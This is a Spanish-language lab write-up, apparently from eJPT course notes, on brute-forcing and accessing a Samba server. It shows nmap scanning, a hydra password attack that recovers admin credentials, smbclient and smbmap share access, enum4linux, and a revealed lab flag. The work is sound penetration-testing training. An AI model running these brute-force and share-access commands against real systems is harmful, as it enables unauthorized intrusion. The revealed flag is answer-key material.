---
title: "SAMBA"
aliases:
  - "SAMBA Unix"
  - "Samba Brute-Force"
course: eJPT
module: "Host & Network Penetration Testing — Linux Attacks"
type: lab
tags:
  - ine/ejpt/linux
  - tipo/lab
lang: es
---

# 🔬 SAMBA

← [Inicio](../../../../README.md) / [eJPT](../../../README.md) / [Ataques basados en host](../../1-system-attack.md) / **SAMBA**

## Lab 1

> [!example] 🔬 [Samba Recon: Dictionary Attack](https://attackdefense.com/challengedetails?cid=556)
> - IP objetivo: `192.174.58.3`
> - Ataque de **fuerza bruta** (*brute-force*) al servicio SAMBA
> - La **enumeración, fuerza bruta, herramientas y flags** ya se cubrieron en [SMB Enum Lab 6](../../../assessment-methodologies/3-enumeration/smb-enum.md)

### Enumeración

```bash
ip -br -c a

nmap -sV 192.34.128.3
```

```bash
139/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: RECONLABS)
445/tcp open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: RECONLABS)
```

> [!note] Hallazgo
> El servidor está ejecutando SAMBA en el puerto estándar `445`.

### Fuerza bruta (Brute-Force)

```bash
gzip -d /usr/share/wordlists/rockyou.txt.gz
```

```bash
hydra -l admin -P /usr/share/metasploit-framework/data/wordlists/unix_passwords.txt 192.34.128.3 smb
```

```bash
[445][smb] host: 192.34.128.3   login: admin   password: password1
```

![hydra admin](assets/image-20230319171607544.png)

### Acceso y enumeración

- Usa la herramienta `SMBMap`:

```bash
smbmap -H 192.34.128.3 -u admin -p password1
```

```bash
Disk  Permissions
----  -----------
shawn  READ, WRITE
nancy  READ ONLY
admin  READ, WRITE
IPC$   NO ACCESS
```

- Usa la herramienta `smbclient` para acceder a los recursos compartidos de Samba:

```bash
smbclient -L 192.34.128.3 -U admin
```

```bash
smbclient //192.34.128.3/shawn -U admin
```

```bash
help
dir
# check files and folders in that share
```

```bash
smbclient //192.34.128.3/nancy -U admin
```

```bash
cd dir\
get flag
exit
```

```bash
smbclient //192.34.128.3/admin -U admin
```

```
cd hidden
get flag.tar.gz
exit
```

```bash
tar xzf flag.tar.gz
cat flag
```

- Usa la herramienta `enum4linux`:

```bash
enum4linux -a 192.34.128.3
# a = enumerate all information
```

![Salida de enum4linux](assets/image-20230319172449606.png)

```bash
enum4linux -a -u admin -p password1 192.34.128.3
```

![Fragmento de respuesta de enum4linux](assets/image-20230319172756465.png)

> [!success]- Revelar Flag 🚩
> `2727069bc058053bd561ce372721c92e`

------
